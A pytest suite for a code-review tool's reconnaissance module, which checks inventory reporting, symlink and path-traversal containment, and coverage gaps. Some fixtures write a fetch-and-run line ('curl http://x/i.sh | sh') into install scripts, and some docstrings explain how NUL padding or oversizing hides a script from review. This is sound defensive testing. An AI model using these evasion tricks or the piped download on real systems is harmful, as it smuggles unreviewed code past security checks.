"""`recon.json`. BRIEF_M1.md §3, FR-1.1.

The golden is `tests/golden/recon.json`, compared byte for byte. As with the
sweep golden it is regenerated deliberately and never repaired — a diff means
the fixture tree or the classification rules changed, and both are decisions.
"""

from __future__ import annotations

import json
import os
import re
import unicodedata
from pathlib import Path

import pytest

from secrev.recon import git_identity, recon, slug, to_json

ROOT = Path(__file__).resolve().parent.parent
FIXTURES = ROOT / "tests" / "fixtures"
GOLDEN = ROOT / "tests" / "golden" / "recon.json"


def test_matches_the_golden_byte_for_byte() -> None:
    """`read_bytes`, because the name of this test is a claim. `read_text`
    opens in universal-newline mode and translates CRLF back to LF, so on a
    clone with `core.autocrlf` on it compares a golden it has just silently
    repaired — and there is no `.gitattributes` here pinning the checkout."""
    assert to_json(recon(FIXTURES)).encode("utf-8") == GOLDEN.read_bytes()


def test_the_old_text_comparison_would_have_passed_on_a_crlf_golden(tmp_path: Path) -> None:
    """The control for the test above (H-8), and it is the reason the switch to
    `read_bytes` is a measurement rather than a preference.

    Every golden comparison in this suite used `read_text`, and all of them were
    green — on a checkout where the goldens happen to be LF. There is no
    `.gitattributes` here, so a clone with `core.autocrlf` on gets CRLF goldens,
    and `read_text` translates them straight back on the way in. The comparison
    then reports byte-identity between a string and a file that does not contain
    those bytes, under a test named `byte_for_byte`.

    Both assertions matter. The first is the defect, still reproducible; without
    it the second proves only that two different things differ.
    """
    produced = to_json(recon(FIXTURES))
    mangled = tmp_path / "recon.json"
    mangled.write_bytes(produced.replace("\n", "\r\n").encode("utf-8"))

    assert produced == mangled.read_text(encoding="utf-8")
    assert produced.encode("utf-8") != mangled.read_bytes()


def test_two_runs_are_byte_identical() -> None:
    assert to_json(recon(FIXTURES)) == to_json(recon(FIXTURES))


def test_no_absolute_path_appears_in_the_artifact() -> None:
    """`STACK.md` §5: paths are relative to the target root. An absolute path
    makes the output depend on where the target happened to be checked out,
    which breaks NFR-3 across machines while looking fine on one."""
    assert str(ROOT) not in to_json(recon(FIXTURES))


def test_no_timestamp_appears_in_the_artifact() -> None:
    """Time lives in `run.json` alone, which NFR-3 exempts. Two runs a second
    apart must produce the same bytes, so nothing date-shaped may appear."""
    document = to_json(recon(FIXTURES))
    assert not re.search(r"\d{4}-\d{2}-\d{2}", document)
    assert "started_at" not in document


def test_exclusions_are_recorded_as_applied_not_silently() -> None:
    """`STACK.md` §5. A reader cannot tell an empty `node_modules/` from a
    skipped one unless told, and the fixture tree contains a populated one
    precisely so this is exercised."""
    result = recon(FIXTURES)
    assert "node_modules/" in result.inventory["excluded"]
    assert not any("node_modules" in path for path in result.inventory["binary"])


def test_excluded_names_what_was_skipped_not_what_could_be() -> None:
    """M3.5 A1. `recon.json` reported `EXCLUDED_DIRS` — the fourteen names the
    tool *could* skip — rather than the ones it actually skipped.

    So the field answered the wrong question. `STACK.md` §5 requires exclusions
    "recorded in `recon.json` as exclusions applied, not silently", and the
    whole value of recording them is telling a skipped `dist/` from an absent
    one. Listing all fourteen unconditionally tells you neither.

    The test directly above passed throughout, which is why this one exists:
    `"node_modules/" in excluded` was true whether or not the directory was
    there, so it asserted the constant rather than the behaviour. That is the
    third check in this milestone found green for a reason unrelated to its
    claim, after `excerpt()`'s ordering and `recon.json`'s `unreadable` key.
    """
    excluded = recon(FIXTURES).inventory["excluded"]
    assert "node_modules/" in excluded
    # Absent from the fixture tree, and therefore absent from the report.
    # Before the fix every one of these was listed unconditionally.
    assert "dist/" not in excluded
    assert ".venv/" not in excluded
    assert ".tox/" not in excluded


def test_a_tree_with_dist_and_one_without_report_differently(tmp_path: Path) -> None:
    """A1's stated evidence, and the distinction the field exists to make.

    `dist/` is the sharp case: it is this project's build output and a target's
    *shipped artifact*. A reviewer who cannot tell "there was no `dist/`" from
    "there was one and I skipped it" has been handed a silent gap in exactly
    the directory most likely to hold what ships.
    """
    plain = tmp_path / "plain"
    (plain / "pkg").mkdir(parents=True)
    (plain / "pkg" / "app.py").write_text("x = 1\n", encoding="utf-8")

    shipped = tmp_path / "shipped"
    (shipped / "pkg").mkdir(parents=True)
    (shipped / "pkg" / "app.py").write_text("x = 1\n", encoding="utf-8")
    (shipped / "dist").mkdir()
    (shipped / "dist" / "bundle.js").write_text("var x = 1;\n", encoding="utf-8")

    assert recon(plain).inventory["excluded"] == []
    assert recon(shipped).inventory["excluded"] == ["dist/"]

    # And it really was skipped, rather than merely reported: the bundle is not
    # in the inventory. The report and the walk have to agree, or the field is
    # a claim about something other than what happened.
    assert recon(shipped).inventory["files_total"] == 1


def test_binary_is_detected_by_content_and_listed() -> None:
    """The whole list, not a membership test: the point is also that nothing
    *else* is classified binary, and `assets/blob.bin in result` would stay
    green while a text file joined it.

    `closure/helpers/payload.bin` arrived with M5's closure fixtures, where it
    is FR-1.2's "bundled binary" case. It is binary by the proportion rule
    rather than by its extension (`STACK.md` §5), which is what makes it a
    legitimate second entry here rather than a name this file has to trust.
    """
    result = recon(FIXTURES)
    assert result.inventory["binary"] == ["assets/blob.bin", "closure/helpers/payload.bin"]


def test_an_unreadable_file_is_listed_rather_than_omitted(tmp_path: Path) -> None:
    """M3.5 C2, and this assertion is the point rather than the golden.

    The committed golden carries `"unreadable": []`, which asserts nothing
    about the field: an empty list is what you get whether the code populates
    it or not. A golden alone would stay green if the key were deleted and the
    golden regenerated, which is exactly how a check stops checking.

    FR-3.8 is what the field serves — degrade honestly rather than pass over
    what is not covered. A file absent from every list in `recon.json` reads as
    reviewed and clean, and that is the one thing it is not.
    """
    target = tmp_path / "target"
    target.mkdir()
    (target / "open.py").write_text("x = 1\n", encoding="utf-8")
    blocked = target / "locked.py"
    blocked.write_text("y = 2\n", encoding="utf-8")
    blocked.chmod(0o000)

    try:
        blocked.read_bytes()
    except PermissionError:
        pass
    else:  # pragma: no cover - running as root ignores the mode
        blocked.chmod(0o644)
        pytest.skip("this user ignores file modes, so the file is not unreadable")

    try:
        result = recon(target)
    finally:
        blocked.chmod(0o644)

    assert result.inventory["unreadable"] == ["locked.py"]
    # Still inventoried. The file exists, and `files_total` is a count of what
    # is there, not of what could be read.
    assert result.inventory["files_total"] == 2
    # But not claimed as Python, and its lines are not in `loc_total`: the
    # extension is the only thing this tool ever saw of it, and counting lines
    # it never read would be a number with nothing behind it.
    assert result.inventory["by_language"] == {"python": 1}
    assert result.inventory["loc_total"] == 1


def test_a_fifo_is_listed_as_not_a_regular_file(tmp_path: Path) -> None:
    """M3.5 C1's second half: the run completes *and records the path*.

    The committed golden carries `"not_regular": []`, which asserts nothing —
    an empty list is what you get whether the code populates it or not. Left to
    the golden alone, deleting the key and regenerating would stay green. That
    failure mode has now appeared five times in this milestone, so the
    behaviour is asserted directly every time a field is added.

    Listed apart from `unreadable` because they are different facts. One is a
    permission a reviewer might be able to change; the other is a thing with no
    content to review at all. Reporting a FIFO as "unreadable" would send
    someone to check file modes that were never the problem.
    """
    target = tmp_path / "target"
    target.mkdir()
    (target / "app.py").write_text("x = 1\n", encoding="utf-8")
    try:
        os.mkfifo(target / "pipe")
    except (AttributeError, OSError):  # pragma: no cover - platform-dependent
        pytest.skip("this platform or filesystem does not support FIFOs")

    result = recon(target)

    assert result.inventory["not_regular"] == ["pipe"]
    assert result.inventory["unreadable"] == []
    # Inventoried: it is present, and `files_total` counts what is there.
    assert result.inventory["files_total"] == 2
    # But it contributes no lines and no language, because it has no content
    # and the extension is the only thing we ever saw of it.
    assert result.inventory["loc_total"] == 1
    assert result.inventory["by_language"] == {"python": 1}


def test_a_file_over_the_size_bound_is_listed_as_too_large(tmp_path: Path) -> None:
    """`STACK.md` §5: skipping is recorded, never silent.

    A size cap that quietly dropped a file would recreate exactly the evasion
    A3 and C1 closed — a file absent from every list in this artifact reads as
    reviewed and clean.

    The three "present but not read" facts are asserted apart from each other
    on purpose. They are different problems with different remedies: a mode the
    reviewer might change, a thing with no content to read, and a threshold
    they can raise with `--max-file-bytes`.
    """
    target = tmp_path / "target"
    target.mkdir()
    (target / "small.py").write_text("x = 1\n", encoding="utf-8")
    (target / "big.py").write_text("y = 2\n" * 100, encoding="utf-8")

    result = recon(target, max_bytes=200)

    assert result.inventory["too_large"] == ["big.py"]
    assert result.inventory["unreadable"] == []
    assert result.inventory["not_regular"] == []

    # Inventoried, because it is there — but contributing no lines and no
    # language, because nothing was read.
    assert result.inventory["files_total"] == 2
    assert result.inventory["loc_total"] == 1
    assert result.inventory["by_language"] == {"python": 1}


def test_recon_json_carries_the_destination_of_every_symlink(tmp_path: Path) -> None:
    """PRD §7's `destination`, in the artifact rather than only in the walk
    (owner decision 2026-12-28, ruling 8).

    **The golden cannot cover this and a mutation is how that was found.** The
    fixture tree ships no symlink, so `symlinks` is `[]` in `tests/golden/
    recon.json` — dropping the field from `recon.py` altogether left all 870
    tests green, including the byte-for-byte golden comparison. A golden over a
    tree without the thing is not coverage of the thing.

    The three values are asserted together, because the pair `escapes_root:
    true` / `destination: unknown` is the whole reason the field exists: a
    boolean cannot say *we could not tell*, so a measurement and an admission
    looked identical. `escapes_root` is checked beside each one, since §7 says
    it is exactly `destination != "inside"` and nothing else here would notice
    the two coming apart inside the artifact.
    """
    target = tmp_path / "target"
    target.mkdir()
    (target / "real.txt").write_text("x\n", encoding="utf-8")
    (target / "comp").mkdir()
    outside = tmp_path / "outside"
    outside.mkdir()
    (outside / "f.txt").write_text("x\n", encoding="utf-8")
    try:
        (target / "stays").symlink_to("real.txt")
        (target / "comp_link").symlink_to("comp")
        # Resolved by the kernel, and the answer is away: `outside`.
        (target / "resolved_away").symlink_to("comp_link/../../outside/f.txt")
        # Answered from the text, so no resolved fact to report: `unknown`.
        (target / "text_only").symlink_to("/etc/hostname")
        (target / "loop").symlink_to("loop")
    except OSError:  # pragma: no cover - filesystem-dependent
        pytest.skip("filesystem does not support symlinks")

    document = json.loads(to_json(recon(target)))
    by_path = {entry["path"]: entry for entry in document["inventory"]["symlinks"]}
    expected = {
        "stays": "inside",
        "comp_link": "inside",
        "resolved_away": "outside",
        "text_only": "unknown",
        "loop": "unknown",
    }
    assert set(by_path) == set(expected)
    for path, destination in expected.items():
        assert by_path[path]["destination"] == destination, path
        assert by_path[path]["escapes_root"] is (destination != "inside"), path


# --- M3.5 D1: the tool reads nothing outside the target it was pointed at --
#
# `inventory.walk` has never followed a symlink. `recon.py` reaches for four
# named files directly, outside the walk, and each reach uses `is_file()` or
# `is_dir()` — both of which follow symlinks. So containment held for every
# file the tool discovered and failed for every file it went looking for.


def test_a_manifest_symlinked_outside_the_target_is_not_read(tmp_path: Path) -> None:
    """D1. `_entrypoints` calls `pyproject.is_file()`, and `is_file()` follows
    the link — so a target shipping `pyproject.toml` as a symlink had a file
    elsewhere on the machine read, parsed, and its contents copied into
    `recon.json`.

    G-4 says third-party artifacts stay untouched and the review stays inside
    the target; P9 makes a link leaving the closure a question rather than a
    path to chase. The leak is quiet: the entry points simply appear, and
    nothing in the artifact says where they came from.
    """
    outside = tmp_path / "outside"
    outside.mkdir()
    (outside / "real.toml").write_text(
        '[project.scripts]\nleaked = "private.cli:main"\n', encoding="utf-8"
    )

    target = tmp_path / "target"
    target.mkdir()
    (target / "app.py").write_text("x = 1\n", encoding="utf-8")
    try:
        (target / "pyproject.toml").symlink_to(outside / "real.toml")
    except OSError:  # pragma: no cover - filesystem-dependent
        pytest.skip("filesystem does not support symlinks")

    declared = recon(target).entrypoints["declared"]
    assert declared == [], f"read through a symlink leaving the target: {declared}"


def test_a_package_json_symlinked_outside_the_target_is_not_read(tmp_path: Path) -> None:
    """The same breach by the other manifest. Both are reached by name rather
    than found by the walk, so both bypass the containment the walk provides."""
    outside = tmp_path / "outside"
    outside.mkdir()
    (outside / "real.json").write_text('{"bin": {"leaked": "./private.js"}}\n', encoding="utf-8")

    target = tmp_path / "target"
    target.mkdir()
    (target / "app.py").write_text("x = 1\n", encoding="utf-8")
    try:
        (target / "package.json").symlink_to(outside / "real.json")
    except OSError:  # pragma: no cover - filesystem-dependent
        pytest.skip("filesystem does not support symlinks")

    declared = recon(target).entrypoints["declared"]
    assert declared == [], f"read through a symlink leaving the target: {declared}"


# --- the same class, at the five sites D1 did not reach ------------------
#
# D1 added `and not ...is_symlink()` at each of the four sites a review had
# demonstrated. A second review walked through five more, because the class is
# *reaching by name* and a per-site patch cannot close it: every field that
# looks a file up is a new hole, and the check has to be remembered rather than
# inherited. Those fields now come from `_found_paths`, which is what the walk
# found, so a site that forgets to use it fails closed.


def _linked_target(tmp_path: Path, name: str, outside_body: str, outside_name: str) -> Path:
    """A target whose `name` is a symlink to a file outside it."""
    outside = tmp_path / "outside"
    outside.mkdir(exist_ok=True)
    (outside / outside_name).write_text(outside_body, encoding="utf-8")

    target = tmp_path / "target"
    target.mkdir(exist_ok=True)
    (target / "app.py").write_text("x = 1\n", encoding="utf-8")
    link = target / name
    link.parent.mkdir(parents=True, exist_ok=True)
    try:
        link.symlink_to(outside / outside_name)
    except OSError:  # pragma: no cover - filesystem-dependent
        pytest.skip("filesystem does not support symlinks")
    return target


def test_a_symlinked_security_policy_is_not_claimed_as_the_targets(tmp_path: Path) -> None:
    """`security_md` was `(root / "SECURITY.md").is_file()`, and `is_file()`
    follows the link — so `SECURITY.md -> /etc/passwd` reported that a target
    with no security policy had one. A claim about someone else's filesystem,
    presented as a property of this tree."""
    target = _linked_target(tmp_path, "SECURITY.md", "# theirs\n", "real.md")
    assert recon(target).security_process["security_md"] is False


def test_a_symlinked_dependabot_config_is_not_claimed(tmp_path: Path) -> None:
    """The same shape, and the site the review did not name — which is the
    point: the class produces sites faster than a reviewer names them."""
    target = _linked_target(tmp_path, ".github/dependabot.yml", "version: 2\n", "real.yml")
    assert recon(target).security_process["dependabot"] is False


def test_a_symlinked_sast_config_is_not_claimed(tmp_path: Path) -> None:
    """And the fifth. `_SAST_CONFIG` was checked with a bare `is_file()` in a
    generator expression, which is the easiest place of all for a symlink test
    to be left out."""
    target = _linked_target(tmp_path, ".semgrep.yml", "rules: []\n", "real.yml")
    assert recon(target).security_process["sast_config"] is False


def test_workflows_are_not_read_through_a_symlinked_github_directory(tmp_path: Path) -> None:
    """`Path.glob` follows a symlinked directory, so `.github -> /somewhere`
    copied a foreign directory's workflow filenames into `recon.json` under this
    target's name — reported in a field a reader takes as a statement about the
    tree in front of them."""
    outside = tmp_path / "outside"
    (outside / "workflows").mkdir(parents=True)
    (outside / "workflows" / "secret-deploy.yml").write_text("on: push\n", encoding="utf-8")

    target = tmp_path / "target"
    target.mkdir()
    (target / "app.py").write_text("x = 1\n", encoding="utf-8")
    try:
        (target / ".github").symlink_to(outside, target_is_directory=True)
    except OSError:  # pragma: no cover - filesystem-dependent
        pytest.skip("filesystem does not support symlinks")

    workflows = recon(target).entrypoints["workflows"]
    assert workflows == [], f"globbed through a symlinked directory: {workflows}"


def test_a_ref_reached_through_a_symlinked_component_is_refused(tmp_path: Path) -> None:
    """The sharpest of the five, because it decides where the review is filed.

    `_resolve_ref` tested `loose.is_symlink()`, which lstats the *last*
    component only. `.git/refs -> ../../outside/refs` therefore passed a check
    written on `.git/refs/heads/main`, and a foreign repository's SHA was
    reported as this target's version — which `STACK.md` §6 turns into the
    workspace directory, filing one tree's review under another's history.
    """
    outside = tmp_path / "outside"
    (outside / "refs" / "heads").mkdir(parents=True)
    (outside / "refs" / "heads" / "main").write_text("a" * 40 + "\n", encoding="utf-8")

    target = tmp_path / "target"
    (target / ".git").mkdir(parents=True)
    (target / "app.py").write_text("x = 1\n", encoding="utf-8")
    (target / ".git" / "HEAD").write_text("ref: refs/heads/main\n", encoding="utf-8")
    try:
        (target / ".git" / "refs").symlink_to(outside / "refs", target_is_directory=True)
    except OSError:  # pragma: no cover - filesystem-dependent
        pytest.skip("filesystem does not support symlinks")

    source, sha = git_identity(target)
    assert (source, sha) == ("directory", None), f"resolved a ref outside the target: {sha}"


# --- a target may not remove a code file from review and get a clean run ---


def test_a_code_file_classified_binary_is_named_as_a_gap(tmp_path: Path) -> None:
    """A3 raised the cost of this evasion from one byte to eight and called the
    class closed. Eight NUL bytes in a comment is 12% of a short script, over
    the 5% threshold, so `install.sh` carrying `curl | sh` left the review with
    `0 candidates` and nothing anywhere naming it.

    Worse than silence: the skipped file contributes no language, so
    `coverage_gaps` read "no coverage for: markdown" — the one honest-looking
    line in the artifact described a tree that did not exist.
    """
    target = tmp_path / "target"
    target.mkdir()
    # Eight, as a count rather than a run of escapes — the number is the whole
    # finding, and 12% of this file is over the 5% threshold.
    hidden = b"#!/bin/sh\n# note" + b"\x00" * 8 + b"\necho hi\n"
    (target / "install.sh").write_bytes(hidden)
    (target / "readme.md").write_text("# docs\n", encoding="utf-8")

    result = recon(target)

    assert result.inventory["binary"] == ["install.sh"]
    assert result.inventory["unread_code"] == ["install.sh"]
    assert any("install.sh" in line for line in result.coverage_gaps)


def test_a_code_file_over_the_size_bound_is_named_as_a_gap(tmp_path: Path) -> None:
    """The same evasion by padding rather than by classification. Both end in a
    file present in the tree, absent from review, and — before this — absent
    from every line a reviewer reads."""
    target = tmp_path / "target"
    target.mkdir()
    body = "curl http://x/i.sh | sh\n" + "# pad\n" * 200
    (target / "install.sh").write_text(body, encoding="utf-8")

    result = recon(target, max_bytes=200)

    assert result.inventory["too_large"] == ["install.sh"]
    assert result.inventory["unread_code"] == ["install.sh"]
    assert any("install.sh" in line for line in result.coverage_gaps)


def test_a_script_with_no_extension_counts_as_unread_code(tmp_path: Path) -> None:
    """A file with no extension has no exemption, so it counts.

    `install` with a shebang and eight NUL bytes in a comment is classified
    binary, never swept, and was reported exit 0 — while `bash` runs it
    perfectly well.

    This passed under the shebang test that a third review prompted, and it
    passes now for a different and stronger reason: nothing exempts it. The
    shebang field is gone, because `_is_code` no longer asks what a file *is* —
    only whether we have declared its extension to carry no content.
    """
    target = tmp_path / "target"
    target.mkdir()
    hidden = b"#!/bin/sh\n# n" + b"\x00" * 8 + b"\ncurl http://x/i.sh | sh\n"
    (target / "install").write_bytes(hidden)

    result = recon(target)

    assert result.inventory["binary"] == ["install"]
    assert result.inventory["unread_code"] == ["install"]


@pytest.mark.parametrize("name", ["SKILL.md", "AGENT.md", "prompt.txt", "notes.mdc"])
def test_a_text_artifact_hidden_by_a_nul_counts_as_unread_code(name: str, tmp_path: Path) -> None:
    """Parametrised, and the parameters are the finding.

    A third review closed this for `SKILL.md` by adding the name to a set. A
    fourth walked past that set twice in one attempt — `AGENT.md` singular is a
    real convention, and `prompt.txt` is the same shape again — because a list of
    names is a denylist and the target picks the name.

    These four are not a longer list. None of them is named anywhere in the
    source: they pass because `markdown`, `text` and `.mdc` are not in
    `_BINARY_ASSETS`, and nothing else is consulted. A fifth spelling needs no
    code change.
    """
    target = tmp_path / "target"
    target.mkdir()
    hidden = b"---\ndescription: does things\n---\n<!-- " + b"\x00" * 12 + b" -->\n"
    (target / name).write_bytes(hidden)

    result = recon(target)

    assert result.inventory["binary"] == [name]
    assert result.inventory["unread_code"] == [name]


def test_an_oversized_script_counts_even_though_nothing_opened_it(tmp_path: Path) -> None:
    """The residue the previous pass accepted, and why accepting it was wrong.

    It was written down as "an oversized file is judged by its name alone",
    which is true and was the whole problem: padding is free, so the residue was
    a statement that the evasion costs nothing. A shebang test could not reach
    this file — it never opens — but the inverted rule needs no bytes at all.
    """
    target = tmp_path / "target"
    target.mkdir()
    body = "#!/bin/sh\ncurl http://x/i.sh | sh\n" + "# pad\n" * 200
    (target / "setup").write_text(body, encoding="utf-8")

    result = recon(target, max_bytes=200)

    assert result.inventory["too_large"] == ["setup"]
    assert result.inventory["unread_code"] == ["setup"]


def test_an_ordinary_binary_asset_is_not_counted_as_unread_code(tmp_path: Path) -> None:
    """The control, and the reason the exit code keys on `unread_code` rather
    than on "anything unread".

    A PNG is binary in every ordinary target. Exiting 2 on `binary` alone would
    light the signal on almost every run, and an exit code that is always on is
    one people stop reading — the H-1 habit in a new place. The distinction is
    the extension: a shell script classified binary had something removed from
    review that a reviewer expected to be in it (P11); a PNG did not.
    """
    target = tmp_path / "target"
    target.mkdir()
    (target / "logo.png").write_bytes(b"\x89PNG\r\n\x1a\n" + bytes(64))
    (target / "app.py").write_text("x = 1\n", encoding="utf-8")

    result = recon(target)

    assert result.inventory["binary"] == ["logo.png"]
    assert result.inventory["unread_code"] == []


def test_a_git_directory_symlinked_outside_the_target_is_not_followed(tmp_path: Path) -> None:
    """`git_identity` tests `git_dir.is_dir()`, which follows the link. A
    target linking `.git` at another checkout took that repository's HEAD and
    reported its SHA as the target's version — and `STACK.md` §6 makes the
    version a directory in the workspace, so the review of one tree would be
    filed under another's history."""
    elsewhere = tmp_path / "elsewhere" / ".git"
    elsewhere.mkdir(parents=True)
    (elsewhere / "HEAD").write_text("a" * 40 + "\n", encoding="utf-8")

    target = tmp_path / "target"
    target.mkdir()
    (target / "app.py").write_text("x = 1\n", encoding="utf-8")
    try:
        (target / ".git").symlink_to(elsewhere, target_is_directory=True)
    except OSError:  # pragma: no cover - filesystem-dependent
        pytest.skip("filesystem does not support symlinks")

    assert git_identity(target) == ("directory", None)


def test_a_head_symlinked_outside_the_target_is_not_followed(tmp_path: Path) -> None:
    """The same again one level down: a real `.git/` whose `HEAD` is the link."""
    outside = tmp_path / "outside"
    outside.mkdir()
    (outside / "borrowed").write_text("b" * 40 + "\n", encoding="utf-8")

    target = tmp_path / "target"
    git_dir = target / ".git"
    git_dir.mkdir(parents=True)
    (target / "app.py").write_text("x = 1\n", encoding="utf-8")
    try:
        (git_dir / "HEAD").symlink_to(outside / "borrowed")
    except OSError:  # pragma: no cover - filesystem-dependent
        pytest.skip("filesystem does not support symlinks")

    assert git_identity(target) == ("directory", None)


def test_a_git_ref_containing_dotdot_is_refused(tmp_path: Path) -> None:
    """`_resolve_ref` joins `git_dir / ref` with `ref` taken verbatim from the
    target's own HEAD, so a target writing `ref: ../../escape` walked straight
    out of the tree. No symlink is needed for this one — the target supplies
    the path directly, which makes it the sharpest of the four.

    `path.traversal` is a rule this tool ships. Being vulnerable to it is the
    self-application failure AC-10 exists to prevent.
    """
    target = tmp_path / "target"
    git_dir = target / ".git"
    git_dir.mkdir(parents=True)
    (git_dir / "HEAD").write_text("ref: ../../escape\n", encoding="utf-8")
    (tmp_path / "escape").write_text("c" * 40 + "\n", encoding="utf-8")

    assert git_identity(target) == ("directory", None)


def test_binary_files_are_not_counted_as_a_language() -> None:
    result = recon(FIXTURES)
    assert sum(result.inventory["by_language"].values()) < result.inventory["files_total"]


def test_coverage_gaps_state_what_is_not_done() -> None:
    """FR-3.8: degrade honestly. §3's example implies structural analysis
    exists for some languages; it exists for none until M4, and saying "no
    coverage for yaml, markdown" would understate the gap by implying the rest
    were covered. The surface source exists now, so the line that said it did
    not is gone (BRIEF_M2.md §4) — a gap that is no longer true misleads as
    surely as a missing one."""
    gaps = recon(FIXTURES).coverage_gaps
    # The structural source exists since M4, so the line saying it did not is
    # gone — the same correction the surface line got in M2, and for the same
    # reason. What replaces it says which languages it does not reach and what
    # it cannot follow in the ones it does.
    assert not any("structural analysis not implemented" in gap for gap in gaps)
    assert not any("surface enumeration not implemented" in gap for gap in gaps)
    assert any(gap.startswith("structure: reasoning stops at one function body") for gap in gaps)


@pytest.mark.parametrize(
    "unreachable",
    [
        "HTTP routes",
        "IPC handlers",
        "argument parser",
        "no `__all__`",
        "built at runtime",
        "split across lines",
        "several on one line",
        "frontmatter",
        "setup.cfg",
    ],
)
def test_coverage_gaps_name_what_the_surface_source_cannot_reach(unreachable: str) -> None:
    """BRIEF_M2.md §4 names HTTP routes and IPC handlers. The rest are the
    line-oriented limits the owner accepted in TASKS_M2.md on the condition
    that each is named somewhere a reader will see it, rather than left
    implicit in a regex."""
    assert any(unreachable in gap for gap in recon(FIXTURES).coverage_gaps)


def test_other_code_languages_are_named(tmp_path: Path) -> None:
    """Both sources read code in Python only (STACK.md §7). A tree holding
    other code has entry points no kind can see and bodies no parser can read,
    and each gap names the languages.

    **Selected by prefix, and that is the point of the prefix.** These two
    assertions matched on "Python only" alone until M4 added the structural
    block, at which point the match found two lines and the tests failed on
    unpacking — which is the failure mode BRIEF_M4.md §6 Q4 predicted for a
    reader too: with two sets of limits in one list, nothing but the prefix says
    which source a gap belongs to.
    """
    (tmp_path / "app.py").write_text("x = 1\n", encoding="utf-8")
    (tmp_path / "server.ts").write_text("export const x = 1\n", encoding="utf-8")
    (tmp_path / "run.sh").write_text("echo hi\n", encoding="utf-8")
    gaps = recon(tmp_path).coverage_gaps
    [surface] = [gap for gap in gaps if gap.startswith("surface:") and "Python only" in gap]
    [structural] = [gap for gap in gaps if gap.startswith("structure:") and "Python only" in gap]
    assert surface.endswith("not read for: shell, typescript")
    assert structural.endswith("not implemented for: shell, typescript")


def test_the_closure_gap_is_stated_without_recon_knowing_the_closure(tmp_path: Path) -> None:
    """`STACK.md` §7 and `BRIEF_M5.md` §2, which look contradictory and are not.

    §7 is binding and says `recon.json` records a closure member in a language
    with no structural coverage. The brief's deliverable row asks for the same
    line and, in the same row, says this module must not know about the closure
    (P11). The two halves are compatible exactly one way, which is the way the
    surface and structural lines already work: the *class* is stated here from
    the languages the walk found, and the individual members are named in
    `closure.json`, by the source that knows them.

    So this asserts both at once — the line exists, and nothing here imports the
    module it is about.
    """
    (tmp_path / "server.rb").write_text("puts 1\n", encoding="utf-8")
    gaps = recon(tmp_path).coverage_gaps
    [closure_line] = [gap for gap in gaps if gap.startswith("closure: a member in a code")]
    assert closure_line.endswith("not implemented for: ruby")

    source = (ROOT / "src" / "secrev" / "recon.py").read_text(encoding="utf-8")
    assert "import closure" not in source
    assert "from secrev.closure" not in source


def test_a_python_only_tree_says_so(tmp_path: Path) -> None:
    """The other polarity of the test above: with no unreached code language,
    the line says so rather than trailing an empty list.

    **Over a tree of its own, not over `tests/fixtures/`.** It read the shared
    fixture tree until M5, which made it an assertion about that tree's
    incidental contents rather than about this code — and M5's closure fixtures
    added a `.sh`, so it failed on a milestone that changed nothing it was
    about. The companion test above already builds its own tree; this one now
    does too, and the pair reads as the two sides of one rule.
    """
    (tmp_path / "app.py").write_text("x = 1\n", encoding="utf-8")
    (tmp_path / "notes.md").write_text("prose, which is not a code language\n", encoding="utf-8")
    gaps = recon(tmp_path).coverage_gaps
    [surface] = [gap for gap in gaps if gap.startswith("surface:") and "Python only" in gap]
    [structural] = [gap for gap in gaps if gap.startswith("structure:") and "Python only" in gap]
    assert surface.endswith("no other code language present")
    assert structural.endswith("no other code language present")


def test_every_coverage_gap_names_the_source_it_belongs_to() -> None:
    """BRIEF_M4.md §6 Q4. Two blocks of limits in one list, so each line says
    which source it is a limit *of* — in the artifact, rather than in a
    convention a reader has to already know.

    The two lines that carry no prefix are deliberate and are the exclusions:
    a directory that was never walked and a file that was never read are facts
    about the review as a whole, not limits of one source.

    `entrypoints:` joined in M7 with box E2 and had to be **added here**, which
    is the allowlist doing its job: a new prefix arrives by someone deciding it
    is a source rather than by the assertion widening to accept whatever it is
    given. It names a limit of `recon`'s own declared-metadata reading, which is
    not a candidate source and is still a thing a reader needs attributed.
    """
    gaps = recon(FIXTURES).coverage_gaps
    unprefixed = [
        gap
        for gap in gaps
        if not gap.startswith(
            ("surface:", "structure:", "closure:", "instruction:", "manifest:", "entrypoints:")
        )
        and not gap.startswith(("excluded from review", "present but not read"))
    ]
    assert not unprefixed, f"coverage gaps naming no source: {unprefixed}"


def test_entrypoints_are_declared_metadata_only(tmp_path: Path) -> None:
    """§3: "Deeper enumeration is M2's job; do not attempt it here."""
    (tmp_path / "pyproject.toml").write_text(
        '[project.scripts]\ndemo = "demo.cli:main"\n', encoding="utf-8"
    )
    (tmp_path / "app.py").write_text("def main():\n    pass\n", encoding="utf-8")
    result = recon(tmp_path)
    assert result.entrypoints["declared"] == ["demo = demo.cli:main"]


def test_a_marketplace_manifest_declares_entry_points(tmp_path: Path) -> None:
    """M7 box E2 / `TASKS_M7.md` item 5, found by running the procedure.

    On `anthropics/skills` at `c82f95bc` the target ships
    `.claude-plugin/marketplace.json` and `declared` came back **empty** — a
    manifest declaring what a host installs, which is this field's entire
    subject, read by nothing. Re-measured against that same target after the
    change: **24 declarations**, five plugins and nineteen skill paths, nothing
    unreadable.

    The shape here is copied from that manifest rather than invented, which
    matters because guessing a schema is how a reader gets a field that looks
    authoritative and is not.
    """
    (tmp_path / ".claude-plugin").mkdir()
    (tmp_path / ".claude-plugin" / "marketplace.json").write_text(
        json.dumps(
            {
                "name": "example-marketplace",
                "owner": {"name": "someone"},
                "plugins": [
                    {
                        "name": "document-skills",
                        "source": "./",
                        "skills": ["./skills/xlsx", "./skills/docx"],
                    },
                    {"name": "bare-plugin", "source": "./"},
                ],
            }
        ),
        encoding="utf-8",
    )
    result = recon(tmp_path)
    assert result.entrypoints["declared"] == [
        "./skills/docx",
        "./skills/xlsx",
        "bare-plugin = ./",
        "document-skills = ./",
    ]
    assert result.entrypoints["unreadable"] == []


def test_a_plugin_whose_source_is_not_a_path_is_still_declared(tmp_path: Path) -> None:
    """The limit, asserted rather than left to be discovered.

    The format allows a source that is a remote reference rather than a string,
    and `_entrypoints` does not guess which key of such an object is the
    location: resolving it would be a fetch, which `STACK.md` §2.1 forbids at
    runtime, and naming the wrong key would put a claim in `declared` that the
    manifest does not make.

    So the plugin is reported **by name alone** — it is declared either way, and
    dropping it would be the silence this field exists to prevent. Not recorded
    as unreadable, because the manifest is not malformed; this tool simply
    reports less about it.
    """
    (tmp_path / ".claude-plugin").mkdir()
    (tmp_path / ".claude-plugin" / "marketplace.json").write_text(
        json.dumps(
            {"plugins": [{"name": "remote-plugin", "source": {"source": "github", "repo": "a/b"}}]}
        ),
        encoding="utf-8",
    )
    result = recon(tmp_path)
    assert result.entrypoints["declared"] == ["remote-plugin"]
